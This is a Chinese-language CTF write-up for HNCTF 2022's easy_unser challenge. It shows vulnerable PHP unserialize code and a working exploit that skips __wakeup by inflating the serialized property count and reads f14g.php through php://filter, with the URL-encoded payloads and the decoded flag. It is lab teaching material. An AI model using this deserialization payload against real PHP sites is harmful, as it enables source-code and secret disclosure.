---
title: "[HNCTF 2022 WEEK2] easy_unser：绕过 __wakeup + php://filter 伪协议读源码"
date: 2026-12-19 15:07:00 +0800
categories: [CTF竞赛]
tags: [CTF, PHP反序列化, __wakeup绕过, php://filter, 伪协议, 属性个数绕过, WP]
---

{% raw %}
HNCTF 2022 WEEK2 的 PHP 反序列化题，核心是绕过 __wakeup 篡改 want 属性，再用 php://filter 伪协议读源码。body 类的 __destruct 里设了三道坎：todonothing===want 会 die、want=='I can CHANGE you' 会 die、want 是 f14g.php 或 is_file($want) 会 die，所以 want 既不能是文件名本身，又得能读出内容——答案是 php://filter/convert.base64-encode/resource=f14g.php。__wakeup 在反序列化时把 want 改成 "I can CHANGE you"，绕过方法是把序列化串里属性个数 :2: 改成 :3:（属性数大于实际个数时 wakeup 不执行）。unserializeorder 类带 __sleep 和 __toString，是干扰项，不用管。文章给出完整 exp、urlencode 后的 payload、改属性个数前后的对照，以及 base64 解出的 flag NSSCTF{96335341-2520-4597-8b74-56b753140859}。

## [HNCTF 2022 WEEK2]easy_unser
```
 <?php
    include 'f14g.php';
    error_reporting(0);

    highlight_file(__FILE__);

    class body{

    private $want,$todonothing = "i can't get you want,But you can tell me before I wake up and change my mind";

    public function  __construct($want){
        $About_me = "When the object is created,I will be called";
        if($want !== " ") $this->want = $want;
        else $this->want = $this->todonothing;
    }
    function __wakeup(){
        $About_me = "When the object is unserialized,I will be called";
        $but = "I can CHANGE you";
        $this-> want = $but;
        echo "C1ybaby!";

    }
    function __destruct(){
        $About_me = "I'm the final function,when the object is destroyed,I will be called";
        echo "So,let me see if you can get what you want\n";
        if($this->todonothing === $this->want)
            die("鲍勃,别傻愣着!\n");
        if($this->want == "I can CHANGE you")
            die("You are not you....");
        if($this->want == "f14g.php" OR is_file($this->want)){
            die("You want my heart?No way!\n");
        }else{
            echo "You got it!";
            highlight_file($this->want);
            }
    }
}

    class unserializeorder{
        public $CORE = "人类最大的敌人,就是无序. Yahi param vaastavikta hai!<BR>";
        function __sleep(){
            $About_me = "When the object is serialized,I will be called";
            echo "We Come To HNCTF,Enjoy the ser14l1zti0n <BR>";
        }
        function __toString(){
            $About_me = "When the object is used as a string,I will be called";
            return $this->CORE;
        }
    }

    $obj = new unserializeorder();
    echo $obj;
    $obj = serialize($obj);

    if (isset($_GET['ywant']))
    {
        $ywant = @unserialize(@$_GET['ywant']);
        echo $ywant;
    }
?>
人类最大的敌人,就是无序. Yahi param vaastavikta hai!
We Come To HNCTF,Enjoy the ser14l1zti0n
```
todonothing 设成整数
跳过wakeup
伪协议绕过黑名单
class unserializeorder 是干扰项
```
<?php
class body{

    private $want = "php://filter/convert.base64-encode/resource=f14g.php";
    private $todonothing;
}

$b = new body();
echo urlencode(serialize($b));

?>
```
然后把里面":2:"改成":3:"来实现绕过wakeup
```
O%3A4%3A%22body%22%3A2%3A%7Bs%3A10%3A%22%00body%00want%22%3Bs%3A52%3A%22php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Df14g.php%22%3Bs%3A17%3A%22%00body%00todonothing%22%3BN%3B%7D
```
改完
```
O%3A4%3A%22body%22%3A3%3A%7Bs%3A10%3A%22%00body%00want%22%3Bs%3A52%3A%22php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Df14g.php%22%3Bs%3A17%3A%22%00body%00todonothing%22%3BN%3B%7D
```
![image-20261219150708-259nsbf](https://toxic1-sudo.github.io/assets/posts/hnctf2022-easy-unser-php-filter/image-20261219150708-259nsbf.png)
```
PD9waHAKJGZsYWcgPSAiTlNTQ1RGezk2MzM1MzQxLTI1MjAtNDU5Ny04Yjc0LTU2Yjc1MzE0MDg1OX0iOwo/Pg==
```
```
<?php
$flag = "NSSCTF{96335341-2520-4597-8b74-56b753140859}";
?>
```
{% endraw %}
